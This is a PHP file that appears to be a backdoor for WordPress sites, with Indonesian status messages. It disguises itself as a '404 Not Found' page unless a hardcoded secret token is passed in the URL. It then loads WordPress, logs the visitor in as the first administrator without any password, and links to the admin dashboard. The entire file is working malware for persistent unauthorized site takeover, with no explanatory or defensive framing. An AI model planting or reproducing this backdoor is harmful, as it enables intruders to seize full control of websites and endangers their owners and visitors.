<?php
error_reporting(0); ini_set('display_errors', 0);
header("Content-Type: text/html; charset=UTF-8");
header("X-Content-Type-Options: nosniff");
define('ACCESS_TOKEN', 'xXxAptismexXx');
if (!isset($_GET['access']) || $_GET['access'] !== ACCESS_TOKEN) {
    http_response_code(404); echo "<h1>404 Not Found</h1>"; exit;
}
$wp_load = $_SERVER['DOCUMENT_ROOT'] . '/wp-load.php';
if (!file_exists($wp_load)) exit('wp-load.php tidak ditemukan.');
require_once($wp_load);
$admins = get_users(['role'=>'administrator','number'=>1,'orderby'=>'ID','order'=>'ASC']);
if (empty($admins)) exit('Tidak ada admin ditemukan.');
$admin = $admins[0];
wp_clear_auth_cookie(); wp_set_current_user($admin->ID);
wp_set_auth_cookie($admin->ID); do_action('wp_login', $admin->user_login, $admin);
echo "<h1>Login sebagai {$admin->user_login}</h1><a href='/wp-admin/'>Masuk Dashboard</a>"; exit;